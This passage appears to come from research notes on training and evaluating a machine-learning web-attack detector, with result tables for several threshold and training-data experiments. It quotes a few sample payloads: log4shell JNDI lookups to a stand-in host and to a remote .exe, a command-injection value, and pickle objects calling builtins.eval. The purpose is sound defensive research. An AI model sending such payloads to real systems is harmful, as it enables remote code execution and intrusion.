| ECML | 91.42 / 10.52 | 93.84 / 45.04 | 91.18 / 9.70 | 91.37 / 9.87 |
| SR-BH X-WAD | 41.47 / 0.42 | 41.99 / 4.99 | 43.97 / 0.42 | 44.70 / 0.46 |
| ATRDF | 34.93 / 0.03 | 35.17 / 0.01 | 34.96 / 0.13 | 35.25 / 0.23 |
| CSIC | 18.45 / 0.01 | 32.62 / 20.00 | 18.33 / 0.01 | 18.33 / 0.01 |

### Effects (variant minus `b1-both`), option C, method distinct

Paired by seed, in points: mean (lowest to highest) and the number of seeds with the sign of the
mean. **Bold** means clear: at least 4 of 5 seeds agree in sign and the mean is larger than the
seed spread of `b1-both` (last row).

| Variant | Validation det. | Validation FA | ModSec-WP det. | ECML FA | SR-BH X-WAD FA | SR-BH X-WAD det. at 1% FA | ATRDF log4shell det. | CSIC FA | ModSecurity logs det. |
|---|---|---|---|---|---|---|---|---|---|
| B2 | +0.18 (−0.04 to +0.64) 3/5 | +0.68 (+0.04 to +1.25) 5/5 | +1.48 (−0.37 to +3.81) 4/5 | **+62.85 (+34.87 to +84.01) 5/5** | **+8.32 (+4.50 to +13.12) 5/5** | **−12.40 (−18.34 to −6.95) 5/5** | **+5.32 (+2.90 to +6.94) 5/5** | **+79.98 (−0.02 to +100.00) 4/5** | +7.87 (+0.12 to +14.93) 5/5 |
| B3 window | **−1.19 (−1.80 to −0.95) 5/5** | −0.85 (−1.63 to −0.03) 5/5 | **−9.24 (−12.20 to −2.75) 5/5** | −6.10 (−7.93 to −3.58) 5/5 | **−0.14 (−0.18 to −0.09) 5/5** | +1.12 (−0.06 to +2.81) 4/5 | −0.32 (−0.68 to +0.00) 4/5 | −0.02 (−0.03 to +0.00) 4/5 | −13.87 (−26.15 to −8.17) 5/5 |
| B3 split | **−0.93 (−1.35 to −0.71) 5/5** | −0.83 (−1.60 to +0.00) 4/5 | **−7.97 (−12.41 to −2.83) 5/5** | −5.70 (−7.41 to −3.11) 5/5 | −0.10 (−0.15 to −0.03) 5/5 | +1.43 (−0.02 to +3.22) 4/5 | −0.05 (−0.19 to +0.12) 3/5 | −0.01 (−0.02 to +0.00) 4/5 | −12.92 (−22.89 to −7.61) 5/5 |
| `b1-both` seed spread | 0.67 | 2.15 | 2.24 | 7.49 | 0.12 | 9.88 | 1.16 | 0.03 | 22.82 |

AUC and the ranking at 1% false alarms on the set, option C:

| Variant | Validation AUC | ModSec-WP AUC | ECML AUC | CSIC AUC | ModSec-WP det. at 1% | ECML det. at 1% |
|---|---|---|---|---|---|---|
| B2 | **−0.0007 5/5** | **−0.0111 5/5** | **−0.0316 5/5** | **−0.0244 5/5** | **−12.23 5/5** | **−4.93 5/5** |
| B3 window | −0.0002 5/5 | +0.0002 3/5 | +0.0013 5/5 | 0.0000 | +0.35 5/5 | +0.60 5/5 |
| B3 split | −0.0001 5/5 | +0.0005 4/5 | +0.0015 5/5 | 0.0000 | +0.39 5/5 | +1.29 5/5 |
| `b1-both` seed spread | 0.0005 | 0.0026 | 0.0174 | 0.0174 | 4.55 | 4.37 |

With the method request, no B3 effect is clear on any set, and B2 has the same clear false-alarm
rises (ECML +34.5, SR-BH X-WAD +4.6). B2 on the `seeds-v3` models (`b2-vs-v3`) gives the same
picture: ECML false alarms 11.1% → 92.0% (+80.8, clear), SR-BH X-WAD +5.6 (clear), ModSec-WP
+3.1 (clear), and lower AUC on all test sets.

### What B2 shows

We looked at the test-set errors for this analysis (the top fields of the B2 false alarms of
seed 2026 on 8,000 normal requests of ECML, CSIC and SR-BH). No choice used a test set.

1. **The header threshold falls far below the one threshold.** Option C, distinct: header
   −1.82 to 0.59 over the seeds; the one threshold 0.90 to 3.16; query, cookie and body-json
   0.46 to 3.63. The normal validation headers have few distinct values (5,992 in 15,000
   requests), and the model scores them low. So the share of the header values above the
   threshold is reached at a very low score.
2. **So every header value that validation does not have becomes an alarm.** In seed 2026,
   the header is the top field of 6,806 of the 7,400 ECML false alarms (mostly
   `Cookie2: $Version="0"` to `"9"`, also `"1"`, which the B1 header values have), and of all
   8,000 CSIC false alarms (all 8,000 have the same old Konqueror User-Agent). ECML false alarms
   go from 10.9% to 73.7%, CSIC from 0.02% to 80% (100% in 4 seeds), SR-BH X-WAD from 0.3% to
   8.6%. The detection rises only because almost everything is an alarm.
3. **The ranking becomes worse.** The AUC falls on all sets (clear on validation, ModSec-WP,
   ECML and CSIC), and the detection at 1% false alarms on the set falls on ModSec-WP (−12.2)
   and SR-BH (−12.4), clear.
4. **Validation shows the problem only a little:** +0.68 points of false alarms (5/5, not
   clear), because a header value above its threshold is in many requests.

Verdict: **do not take B2.** A threshold for each location needs normal validation data that
shows the variety of each location. Our validation data has this for query, cookie and body
values, not for headers.

### What B3 shows

1. **B3 does not fix ATRDF log4shell** (0.7% → 0.3% window, 0.6% split; not measurable). The
   plan expected that the payload alone scores high. This is true for a short payload, but not
   for the ATRDF payloads. These have a long web address inside the expression, for example
   `${jndi:ldaphttps://<site>/uploads/<hash>.exe}`, and the model scores normal web
   addresses low. Over 400 ATRDF payloads, the median score of the expression alone is −2.5 to
   0.0 (per seed), below all thresholds; the split part gives the same scores. A short
   `${jndi:ldap://evil.example.com/a}` scores 2.4–5.1. The training set has only 98 log4shell
   rows, mostly with `fake.domain` and 4 with `http`. The B1 fixes probably also lowered the
   log4shell scores (the `http://` URLs make web addresses look normal): the same short payload scored 5.5–6.7 with the `seeds-v3` models (0.4–3.5
   points more, mean 2.2).
2. **With the method distinct, the parts raise the thresholds** (option C, seed 2026: 1.34 →
   2.62 window, 2.45 split): parts of long normal values (cookies, JSON bodies) score higher
   than the whole values. So detection falls on all sets: validation −1.2 / −0.9 (clear),
   ModSec-WP −9.2 / −8.0 (clear), ECML −5.5 / −4.5. False alarms also fall (ECML −6.1 / −5.7,
   not measurable).
3. **At the same validation false-alarm rate (method request), nothing changes measurably.**
   The ranking at 1% false alarms on the set rises a little on ModSec-WP, ECML and SR-BH (ECML
   +0.6 / +1.3, SR-BH +1.1 / +1.4), always inside the seed spread.
4. **Window or split, chosen on validation: split.** It loses less validation detection with
   the method distinct (−0.93 against −1.19) and has the same results with the method request.
   The difference between the two is small.
5. **Cost:** the parts add 60–65% more scored entries on validation (each method), and the
   scoring of ATRDF took about three times as long (217 s → 629 s, both methods together, with
   864 million characters in the distinct values).

Verdict: **do not take B3 now.** It does not fix the problem it was for, and with the v3
threshold method it costs detection. The log4shell problem is in the training data (step B4).

## Step B4: attack data for deserialization, cmdi and log4shell

Step B4 of the [improvement plan](improvement-plan.md), 5–6 December 2026. Three additions of
new attack (label 1) training rows, for three types that the model found badly. The base is
`b1-both` (v3 with the two B1 fixes). Nothing else changes: the v3 preset, the same 5 seeds
(2026–2030) and the same validation and test requests. The numbers come from
`data/processed/common/b4-attack-values-v1/manifest.json`, `data/processed/model/training-set-v3-b4/`,
`b4-*/` and the comparisons `b4-vs-b1/` and `b4-vs-b1-request/` (each a `manifest.json`).
Commands: [fix runs with attack data](model-plan.md#fix-runs-with-attack-data-step-b4).

**The step comes from test-set errors.** The three types were chosen from the errors of v3 and
`b1-both` on the test sets: ATRDF cookie attacks (0% found), ATRDF log4shell (0.7%) and
ModSec-WP cmdi (50%). The generator rules were written from the public formats, before we looked
at single test values, and no value or form was copied from a test set. But the test results of
this step are not a fair estimate: the choice of the types used the test sets. Only validation
and the B4 check set are free of this.

### The new values

All public cmdi lists in `data/raw` are already attack values: SecLists commix (8,044 of the
9,618 cmdi values), open-appsec (1,252), PayloadsAllTheThings `Intruder/` (262), HttpParams (43)
and GoTestWAF (17). Fwaf `badqueries.txt` has cmdi-like lines, but they are whole URLs with no
type label (low trust in [the dataset list](../data/raw/DATASETS.md)). The deserialization and
log4shell pages of PayloadsAllTheThings are `.md` files, which the
[review](attack-values-review.md) does not read (they mix payloads with code and prose), and
some objects there are working exploits. So `scripts/attack_samples.py` makes all B4 values. They
are inert samples: reserved hosts and documentation addresses only, only the commands `id`,
`whoami`, `hostname`, `uname -a`, `echo` and `sleep`, and deserialization samples that do not
work (format markers, class names as text, random filler; the pickle samples have no opcode
that calls or builds an object). `tests/test_step_b4.py` checks these rules.

| Type | Made | Removed | Kept | Train / val / test | Forms |
|---|---|---|---|---|---|
| deserialization | 1,500 | 0 | 1,500 | 1,186 / 160 / 154 | Java base64 `rO0AB` 346, Java hex 105, PHP text 212, PHP base64 73, PHP percent-encoded 79, pickle protocol 4 122, protocol 2 49, protocol 0 64, .NET binary 156, .NET JSON `$type` 71, Node 132, Node base64 91 |
| cmdi | 5,000 | 36 | 4,964 | 3,999 / 488 / 477 | separator (`;` `\|` `\|\|` `&&` `&` new line, also encoded) 3,087, `$( )` 952, backticks 925; 484 of them percent-encoded |
| log4shell | 2,000 | 0 | 2,000 | 1,599 / 217 / 184 | alone 905, after a User-Agent 289, as a URL parameter 302, with text 305, two expressions 199; 172 of them percent-encoded |

- No value broke a labeling rule (no empty, comment, short or `{file}` value, none longer than
  4,096 characters).
- Removed cmdi values: 19 are already attack values (for example `&&id`), and 17 have the same
  text (3) or the same skeleton (14) as a test-set field: SR-BH 12, ModSecurity logs 4,
  ModSec-WP 3 and ECML 1 (a value can match more than one set).
- The split is the keyed skeleton split of the other attack values (80/10/10).

### The new training rows

`training-set-v3-b4` is `training-set-v3-b1` plus three new origins. Each train value is used two
times (`--copies 2`), each time with a location from the table:

| Origin | Rows | Locations |
|---|---|---|
| `b4-deser` | 3,622: 2,372 values and 1,250 readable texts of base64 values | cookie 1,441, body-raw 884, body-form 749, header 548 |
| `b4-cmdi` | 7,998 | query 3,239, body-json 1,209, body-form 1,122, cookie 807, header 654, referer-query 552, path 415 |
| `b4-log4shell` | 3,198 | header 1,668, query 778, body-json 460, cookie 292 |

The type cap (25%) stays. Path traversal, SQL injection and XSS keep 25% of the attack weight
each, so the other types share the last 25%. New rows of one type take weight from the other
small types:

| Share of the attack weight | `b1-both` | deser | cmdi | log4shell | all three |
|---|---|---|---|---|---|
| cmdi | 22.3% | 18.4% | 23.1% | 18.8% | 18.2% |
| deserialization | – | 4.3% | – | – | 2.8% |
| log4shell | 0.3% | 0.2% | 0.2% | 4.1% | 2.6% |
| the other small types together | 2.5% | 2.0% | 1.6% | 2.1% | 1.4% |

**The check that the old rows did not change:** without the three B4 origins, all 1,726,592
rows are equal to those of `training-set-v3-b1`, row by row, and the validation and test files
have the same content. Seed 2026 trained this way (`b4-check-2026`) has exactly the
coefficients and thresholds of seed 2026 of `b1-both`, and the same validation and
injected-test results. `tests/test_step_b4.py` builds a small set two times and checks the same.

| Run | Training rows | Attack rows | Time | Memory peak |
|---|---|---|---|---|
| `b4-deser` | 1,727,244 | 181,392 | 745 s | 5.72 GB, swap 0.02 GB |
| `b4-cmdi` | 1,731,620 | 185,768 | 769 s | 5.36 GB, swap 0.11 GB |
| `b4-log4shell` | 1,726,820 | 180,968 | 821 s | 5.78 GB, swap 0.001 GB |
| `b4-all` | 1,738,440 | 192,588 | 764 s | 5.65 GB, swap 0.10 GB |

The other steps: the values file 156 s (with the scan of the six test sets; peak 0.95 GB), the
training set 596 s (peak 7.62 GB, no swap), the cache 159 s (3.93 GB of disk; peak 4.26 GB), the
check run 148 s (peak 6.65 GB, swap 0.05 GB) and the check set 10 s. All steps took about
70 minutes. The limit was 8 GB of RAM and 1.5 GB of swap. We deleted the cache after the runs.

### Results: the mean of the 5 seeds

Option C, method distinct. Each cell is detection / false alarms in %:

| Set | `b1-both` | deser | cmdi | log4shell | all three |
|---|---|---|---|---|---|
| Validation | 98.44 / 1.22 | 98.15 / 1.01 | 98.74 / 1.63 | 98.65 / 1.75 | 98.46 / 1.07 |
| Injected test | 98.85 / 0.30 | 98.68 / 1.48 | 99.02 / 0.41 | 99.05 / 0.34 | 98.73 / 1.32 |
| ModSec-WP | 91.91 / 0.97 | 91.29 / 0.35 | 92.20 / 0.68 | 92.58 / 0.47 | 92.20 / 0.32 |
| ECML | 92.23 / 10.86 | 90.53 / 10.44 | 93.47 / 12.82 | 93.00 / 11.65 | 91.03 / 11.49 |
| SR-BH X-WAD | 42.29 / 0.31 | 38.25 / 0.24 | 47.20 / 0.43 | 44.27 / 0.35 | 37.79 / 0.24 |
| ATRDF | 35.79 / 0.04 | 60.10 / 0.77 | 36.60 / 0.89 | 40.12 / 0.47 | 57.62 / 0.02 |
| CSIC | 18.36 / 0.02 | 18.80 / 0.31 | 19.86 / 0.06 | 19.50 / 0.02 | 19.32 / 0.59 |
| ModSecurity logs (detection) | 24.93 | 25.27 | 44.06 | 37.28 | 27.01 |

With the method request (1% of the normal validation requests), the validation detection is
98.37 (`b1-both`), 97.85, 98.49, 98.38 and 98.21.

AUC / detection at 1% false alarms with the threshold on the test set itself (option C):

| Set | `b1-both` | deser | cmdi | log4shell | all three |
|---|---|---|---|---|---|
| Validation AUC | 0.9984 | 0.9981 | 0.9984 | 0.9985 | 0.9985 |
| ModSec-WP | 0.9895 / 92.63 | 0.9863 / 92.50 | 0.9880 / 93.13 | 0.9856 / 94.03 | 0.9828 / 94.81 |
| ECML | 0.9617 / 68.94 | 0.9532 / 59.53 | 0.9619 / 62.01 | 0.9652 / 67.27 | 0.9558 / 59.68 |
| SR-BH X-WAD | 0.8541 / 47.22 | 0.8539 / 45.96 | 0.9054 / 51.85 | 0.8970 / 49.36 | 0.9090 / 45.41 |
| ATRDF | 0.7855 / 38.61 | 0.8715 / 62.77 | 0.7859 / 37.13 | 0.7893 / 41.52 | 0.8939 / 68.45 |
| CSIC | 0.6091 / 20.54 | 0.6055 / 19.30 | 0.6258 / 20.47 | 0.6042 / 20.45 | 0.6029 / 19.38 |

### Effects (addition minus `b1-both`), option C, method distinct

Paired by seed, in points: mean (lowest to highest) and the number of seeds with the sign of the
mean. **Bold** means clear: at least 4 of 5 seeds agree in sign and the mean is larger than the
seed spread of `b1-both` (last row). Validation is the only set without test-set influence; the
other rows are test evidence only.

| Addition | Validation det. | Validation FA | Injected test FA | ModSec-WP det. | ECML FA | SR-BH X-WAD det. | ATRDF det. | ATRDF FA | CSIC FA | ModSecurity logs det. |
|---|---|---|---|---|---|---|---|---|---|---|
| deser | −0.30 (−1.07 to +0.36) 3/5 | −0.21 (−1.51 to +1.12) 3/5 | **+1.18 (+0.95 to +1.35) 5/5** | −0.62 (−2.12 to +1.20) 4/5 | −0.42 (−4.37 to +5.99) 3/5 | −4.04 (−11.81 to +1.66) 3/5 | **+24.30 (+18.68 to +28.42) 5/5** | **+0.73 (−0.13 to +2.29) 4/5** | +0.29 (+0.00 to +1.46) 2/5 | +0.34 (−18.29 to +13.17) 3/5 |
| cmdi | +0.30 (−0.46 to +0.69) 4/5 | +0.40 (−1.92 to +1.89) 3/5 | +0.11 (−0.31 to +0.42) 4/5 | +0.29 (−1.44 to +1.27) 4/5 | +1.96 (−1.44 to +7.97) 2/5 | +4.90 (−4.57 to +10.78) 4/5 | +0.81 (−3.75 to +3.46) 4/5 | **+0.85 (−0.17 to +1.58) 4/5** | **+0.04 (+0.01 to +0.09) 5/5** | +19.12 (−10.47 to +38.83) 4/5 |
| log4shell | +0.21 (+0.09 to +0.39) 5/5 | +0.52 (−0.52 to +1.39) 4/5 | +0.04 (−0.03 to +0.10) 3/5 | +0.67 (−0.24 to +1.75) 3/5 | +0.79 (−4.11 to +3.27) 3/5 | +1.98 (−3.03 to +7.50) 3/5 | **+4.33 (+2.81 to +5.44) 5/5** | +0.43 (−0.01 to +1.33) 3/5 | +0.01 (+0.00 to +0.02) 3/5 | +12.34 (+2.52 to +25.90) 5/5 |
| all three | +0.02 (−0.42 to +0.40) 3/5 | −0.15 (−2.18 to +1.27) 3/5 | **+1.01 (−0.32 to +1.47) 4/5** | +0.29 (−0.88 to +1.67) 4/5 | +0.63 (−2.95 to +4.36) 3/5 | −4.51 (−11.99 to +0.20) 4/5 | **+21.83 (+13.62 to +26.82) 5/5** | −0.01 (−0.17 to +0.06) 1/5 | **+0.57 (+0.01 to +1.40) 5/5** | +2.07 (−14.86 to +9.03) 4/5 |
| `b1-both` seed spread | 0.67 | 2.15 | 0.33 | 2.24 | 7.49 | 6.76 | 4.15 | 0.17 | 0.03 | 22.82 |

The ranking (AUC, and the detection at 1% false alarms on the set), option C:

| Addition | Injected test AUC | ModSec-WP AUC | ATRDF AUC | ATRDF det. at 1% | ECML det. at 1% | CSIC det. at 1% |
|---|---|---|---|---|---|---|
| deser | **−0.0010 5/5** | **−0.0032 5/5** | +0.0860 5/5 | **+24.15 5/5** | **−9.41 5/5** | **−1.24 5/5** |
| cmdi | −0.0001 2/5 | −0.0015 4/5 | +0.0004 3/5 | **−1.48 4/5** | **−6.93 5/5** | −0.06 3/5 |
| log4shell | −0.0000 2/5 | **−0.0039 5/5** | +0.0039 3/5 | **+2.90 5/5** | −1.67 3/5 | −0.09 3/5 |
| all three | **−0.0007 5/5** | **−0.0067 5/5** | **+0.1085 5/5** | **+29.84 5/5** | **−9.26 5/5** | **−1.15 5/5** |
| `b1-both` seed spread | 0.0004 | 0.0026 | 0.0940 | 1.45 | 4.37 | 0.75 |

Option B gives mostly the same picture. The differences: with cmdi, the gains on SR-BH X-WAD
(+5.77, 4/5) and on the ModSecurity logs (+19.33, 5/5) are clear; deser also raises the CSIC false
alarms clearly (+0.86); the ATRDF gain of log4shell alone is not clear (+1.40), because option B
does not score the fixed browser headers, where ATRDF puts most log4shell payloads. With the
method request (the same false-alarm rate on validation), no addition changes validation
detection measurably (−0.52, +0.12, +0.00, −0.16). The injected-test false alarms of deser and of
all three stay clear (+1.19, +0.91); the ATRDF false alarms of deser and cmdi and the ATRDF gain
of log4shell alone (+4.40, spread 4.76) are then not clear.

### Per attack type (test sets), option C

Detection in %, the mean of the 5 seeds, and the effect (addition minus `b1-both`):

| Set and type | `b1-both` | deser | cmdi | log4shell | all three | Spread |
|---|---|---|---|---|---|---|
| ATRDF log4shell | 0.7 | 1.7 (+1.00) | 0.9 (+0.21) | 36.8 (**+36.11**) | 20.1 (**+19.45**) | 1.16 |
| ATRDF "other" (cookie injection) | 0.0 | 99.8 (**+99.75**) | 0.0 | 0.1 (**+0.09**) | 80.3 (**+80.25**) | 0.02 |
| ATRDF cmdi | 57.8 | 89.7 (**+31.86**, 4/5) | 57.8 (+0.00) | 52.4 (−5.41) | 74.1 (+16.34) | 27.24 |
| ModSec-WP cmdi | 50.3 | 43.0 (−7.26) | 54.9 (+4.60) | 58.7 (+8.42, 5/5) | 53.2 (+2.89) | 15.91 |
| SR-BH X-WAD cmdi | 83.0 | 68.3 (**−14.79**) | 89.5 (**+6.41**, 4/5) | 82.8 (−0.29) | 70.4 (**−12.62**) | 4.71 |
| ModSecurity logs cmdi | 54.5 | 50.1 (−4.36) | 50.2 (−4.26) | 61.4 (+6.89, 5/5) | 61.1 (+6.65, 5/5) | 27.06 |
| ModSecurity logs "other" | 17.8 | 18.5 (+0.67) | 40.6 (+22.74) | 31.5 (+13.67, 5/5) | 19.4 (+1.60) | 26.37 |
| ECML ldapi | 98.4 | 92.2 (**−6.20**) | 98.5 (+0.05) | 98.6 (+0.22) | 90.4 (**−8.02**) | 3.91 |

On validation (option C, method distinct), the small attack types lose a little detection when
they lose weight: "other" 78.8% → 68.8% (deser) and 60.0% (all three), open-redirect 72.5% →
62.5% (deser). But these types have only 16 and 8 validation requests, and log4shell only 6
(no deserialization), so validation cannot measure the three B4 types.

### The B4 check set

The check set has one injected request for each val-split B4 value: 160 deserialization, 488
cmdi and 217 log4shell requests (`data/processed/model/b4-check-set/manifest.json`, made by
`scripts/check_set_scores.py`). It sets no threshold: each seed uses its validation thresholds.
It is free of the test sets, but it has the same generator as the training rows, so it shows
whether the model learned the new forms, not whether they are general.

| Detection (option C, distinct) | `b1-both` | deser | cmdi | log4shell | all three |
|---|---|---|---|---|---|
| deserialization | 2.2 (1.2–3.1) | **87.0** (85.6–88.1) | 3.2 | 3.1 | **83.9** (81.2–86.2) |
| cmdi | 49.4 (40.0–56.4) | 40.6 | **97.1** (95.7–98.4) | 57.0 | **96.0** (95.3–97.1) |
| log4shell | 17.9 (14.8–21.2) | **35.3** | **27.8** | **99.0** (97.7–99.5) | **99.3** (98.6–99.5) |
| all 865 requests | 32.8 | **47.9** | **62.4** | **57.6** | **94.6** (93.9–95.1) |

Bold: clear against `b1-both` (5 of 5 seeds; log4shell with the cmdi rows: 4 of 5). The method
request gives nearly the same numbers.

### What B4 shows

We looked at the test-set errors for this analysis: the top fields of the false alarms of the
injected test and of 40,000 normal ATRDF requests, 400 ATRDF log4shell requests, and probe
values that the training data does not have (for example pickle objects with other module
names). No choice used a test set.

1. **deser finds the ATRDF cookie attacks, but only through one well-known name.** Of the 13,954
   ATRDF "cookie injection" attacks, 13,921 are base64 pickle objects (protocol 4) with
   `builtins.eval`. With deser, 99.8% are found (0% before, clear). This pair is one of the 12
   module and name pairs of the generator, and 7 of the 1,186 train values have it. Probes show
   that the model learned the readable names, not the format: new pickle objects with
   `builtins.eval` are found in 97.5–100% (per seed), with a module name that is not in the
   training data (for example `decimal.Decimal`) in only 0–17.5%, and Java objects with a new
   class name in 27.5–47.5%. The base64 text itself changes with each name, so the n-grams of
   the format marker alone are too weak. So the ATRDF gain is real for this payload, but it
   does not show that the model finds deserialization attacks in general.
2. **deser also gives new false alarms on normal traffic.** One site of the injected test sends
   a real Java serialized object (`rO0AB…`, a feature-flag object of the site) as a cookie in
   190 of the 15,000 normal requests. With deser, this cookie is above the threshold in all 5
   seeds: injected-test false alarms 0.30% → 1.48% (clear). The validation sites do not have
   such a cookie, so validation cannot show this cost. A real Java object in a cookie is not an
   attack by itself, and the model cannot tell it from an attack object.
3. **deser has other costs on the test sets:** SR-BH X-WAD cmdi −14.8 points, ECML ldapi −6.2,
   ECML detection at 1% false alarms on the set −9.4 and the CSIC ranking −1.2 (all clear). The
   deserialization rows take attack weight from cmdi and the small types (cmdi 22.3% → 18.4%,
   see the type-cap table), which probably explains the cmdi loss. We did not analyze the ECML
   and CSIC losses.
4. **log4shell rows teach the expression with a web address.** The jndi expression of the
   ATRDF payloads alone scored −3.1 to −0.5 (median per seed) with `b1-both` and is found in
   1–8%. With the log4shell rows it scores 4.5 to 6.2 and is found in 80–85%. But the ATRDF
   payload is inside a long URL value, and the whole value is found in only 33–39% of the
   requests (ATRDF log4shell 0.7% → 36.8%, clear). The rest is the problem of step B3: the many
   normal pieces of the long URL lower the field score. Now that the expression alone scores
   high, the split scoring of B3 may help; this needs only a scoring run of the `b4-log4shell`
   models.
5. **cmdi rows raise cmdi detection where it was weak, with small costs.** SR-BH X-WAD cmdi
   +6.4 (clear), SR-BH X-WAD detection +4.9 (option B +5.8, clear), ModSecurity logs +19.1
   (option B +19.3, clear), ModSec-WP cmdi +4.6 (not measurable: its spread is 15.9). The check
   set finds 97.1% of the new cmdi forms (49.4% before). Costs: ECML detection at 1% false
   alarms on the set −6.9 (clear), and ATRDF false alarms +0.85 (clear with the method distinct,
   not with the method request). The ATRDF false alarms follow the per-seed threshold: in all
   runs, the seeds with a low threshold flag normal ATRDF paths such as
   `/login/admin/password/<n>` (b1-both seed 2026 too).
6. **All three together are worse than the parts.** With all three, the deser effects (ATRDF
   cookie attacks, the injected-test false alarms, SR-BH cmdi −12.6) stay, and the log4shell
   gain on ATRDF falls to half (36.8% → 20.1%), because the three types share the same 25% of the
   attack weight (log4shell 4.1% → 2.6%). The ModSec-WP AUC falls more (−0.0067, clear).
7. **Validation does not change measurably with any addition** (detection, false alarms and
   AUC, both threshold methods). Validation has only 6 log4shell requests, no deserialization
   request, and the cmdi detection was already 98.4%. So the evidence for B4 is the check set
   (made by the same generator) and the test sets (which chose the types).

### B4 verdict

| Addition | Verdict | Evidence |
|---|---|---|
| deser | ATRDF cookie attacks found (0% → 99.8%), but only through the name `builtins.eval`; new pickle and Java objects are mostly missed. Clear costs: false alarms on a real Java cookie of the injected test (+1.18), SR-BH cmdi −14.8, ECML ranking −9.4 | Test only, plus the check set (87%). Validation: no measurable change |
| cmdi | Helped: SR-BH cmdi +6.4 (clear), ModSecurity logs and SR-BH gains (clear with option B), check set 49% → 97%. Costs: ECML ranking −6.9; small ATRDF and CSIC false-alarm rises that follow the threshold | Test only, plus the check set. Validation: +0.30, not measurable |
| log4shell | Helped: ATRDF log4shell 0.7% → 36.8% (clear), the expression alone is found in 80–85%, check set 18% → 99%. Cost: ModSec-WP AUC −0.0039 (small) | Test only, plus the check set. Validation: +0.21 (5/5), not measurable |
| all three | Worse than cmdi and log4shell: the deser costs stay and the log4shell gain halves | Test only |

Recommendation (the decision is open): take the **cmdi** and **log4shell** rows into the v4 base,
and **do not take deser** in this form. Before that, one run with both (`--exclude-origin
b4-deser`) should confirm that the two work together, because the type cap makes them share
weight. For deserialization, the n-gram model learns names, not the format, and a real Java
object in a cookie looks the same as an attack object; a rule on the decoded structure, or a
model that reads the decoded object, is a better next step. For log4shell, try the B3 split
scoring on the new models.

## Baseline v4

On 6 December 2026. v4 is the v3 setting (weight sqrt(copies), alpha 1e-6, 3 passes, type cap
25%, feature version 2, base64, threshold method distinct; no grid) on `training-set-v4`. The
training set is `training-set-v3` plus the fixes that were kept (see the
[model plan](model-plan.md#baseline-v4)):

| Origin | Step | Training rows |
|---|---|---|
| `url-http` | B1 | 50,000 |
| `header-std` | B1 | 49,962 |
| `b4-cmdi` | B4 | 7,998 |
| `b4-log4shell` | B4 | 3,198 |

Not in v4: the B4 deserialization rows, the threshold for each location (B2) and the scoring in
parts (B3). The numbers come from `data/processed/model/baseline-v4/manifest.json`,
`baseline-v4/eval/manifest.json`, `seeds-v4/`, `v4-vs-b1/`, `v4-vs-b1-request/`, `v4-vs-v3/`,
`v4-vs-v3-request/`, `v4-check-set/`, `threshold-methods-v2/` and `openappsec-compare-v4/`
(each `manifest.json`).

Checks:

- The validation and injected-test requests of `training-set-v4` are the same as those of
  `training-set-v3` (the same content hash).
- Seed 2026 of `seeds-v4` gives exactly `baseline-v4`: the same coefficients and thresholds.
- `threshold-methods-v2` gives the same v2 and v3 results as `threshold-methods-v1`.
- `training-set-v4` is not `training-set-v3-b4` without the deser rows: all B4 rows are put in
  with one generator, so without deser they go to other places. So `seeds-v4` is a new run, and it
  is also the confirmation run of cmdi and log4shell together.

Time and memory (with the memory limit): build 10 minutes, training 11, feature cache 2.5, 5 seeds
with scoring 11.5, evaluation 7; the largest process used at most 4.9 GB.

### Seed runs: v2, v3 and v4 (option C)

Each cell: the mean of the 5 seeds (2026–2030), then the lowest and the highest value, in %. v2
uses its threshold method (request); v3 and v4 use distinct.

| Test set | Detection v2 | Detection v3 | Detection v4 | False alarms v2 | False alarms v3 | False alarms v4 | AUC v3 | AUC v4 |
|---|---|---|---|---|---|---|---|---|
| Validation | 96.48 (96.00–97.49) | 98.37 (97.76–98.61) | 98.70 (98.61–98.79) | 0.32 (0.24–0.41) | 0.76 (0.45–1.61) | 1.05 (0.46–2.15) | 0.9986 | 0.9986 |
| Injected test | 96.60 (95.71–97.87) | 98.77 (98.11–99.07) | 98.99 (98.88–99.05) | 0.11 (0.06–0.23) | 0.24 (0.17–0.28) | 0.33 (0.21–0.39) | 0.9993 | 0.9992 |
| CSIC 2010 | 15.01 (14.04–16.39) | 18.68 (17.34–19.57) | 19.56 (19.48–19.72) | 0.00 (0.00–0.01) | 0.02 (0.01–0.03) | 0.05 (0.04–0.06) | 0.6117 | 0.6105 |
| SR-BH 2020 | 42.16 (32.33–72.61) | 73.82 (72.37–75.27) | 48.94 (45.06–55.19) | 7.22 (3.91–18.63) | 19.01 (18.67–19.33) | 6.83 (6.09–7.83) | 0.8314 | 0.8453 |
| SR-BH 2020, X-WAD labels | 38.48 (28.27–70.84) | 72.09 (70.70–73.51) | 43.59 (39.97–49.24) | 0.88 (0.11–3.85) | 3.90 (3.85–4.06) | 0.35 (0.28–0.47) | 0.8994 | 0.9084 |
| ECML/PKDD 2007 | 86.30 (84.00–90.17) | 92.43 (91.48–93.03) | 92.84 (92.59–93.09) | 3.99 (3.19–6.10) | 11.11 (8.64–13.68) | 12.87 (12.46–13.24) | 0.9603 | 0.9604 |
| ModSec-WP | 78.69 (78.18–79.78) | 91.58 (90.26–92.73) | 92.69 (92.33–92.96) | 0.05 (0.04–0.07) | 0.34 (0.16–0.55) | 0.47 (0.27–0.75) | 0.9777 | 0.9836 |
| ATRDF 2023 | 32.98 (32.64–34.11) | 35.27 (34.29–37.73) | 39.03 (38.60–39.30) | 0.00 (0.00–0.00) | 0.00 (0.00–0.01) | 0.29 (0.01–1.36) | 0.7979 | 0.8028 |
| ModSecurity logs (body logged) | 8.50 (5.80–12.47) | 25.85 (17.09–31.09) | 36.08 (30.80–49.44) | – | – | – | – | – |

The detection of the v4 seeds is closer together than that of the v3 seeds on most sets (for
example ATRDF 38.60–39.30 against 34.29–37.73), but not on SR-BH and the ModSecurity logs.

### v4 against `b1-both` and v3

The mean of the 5 seeds, option C, method distinct. Detection / false alarms in %:

| Set | v3 (`seeds-v3`) | `b1-both` | v4 (`seeds-v4`) |
|---|---|---|---|
| Validation | 98.37 / 0.76 | 98.44 / 1.22 | 98.70 / 1.05 |
| Injected test | 98.77 / 0.24 | 98.85 / 0.30 | 98.99 / 0.33 |
| ModSec-WP | 91.58 / 0.34 | 91.91 / 0.97 | 92.69 / 0.47 |
| ECML | 92.43 / 11.11 | 92.23 / 10.86 | 92.84 / 12.87 |
| SR-BH X-WAD | 72.09 / 3.90 | 42.29 / 0.31 | 43.59 / 0.35 |
| ATRDF | 35.27 / 0.00 | 35.79 / 0.04 | 39.03 / 0.29 |
| CSIC | 18.68 / 0.02 | 18.36 / 0.02 | 19.56 / 0.05 |
| ModSecurity logs (detection) | 25.85 | 24.93 | 36.08 |

With the method request (1% of the normal validation requests), the validation detection is
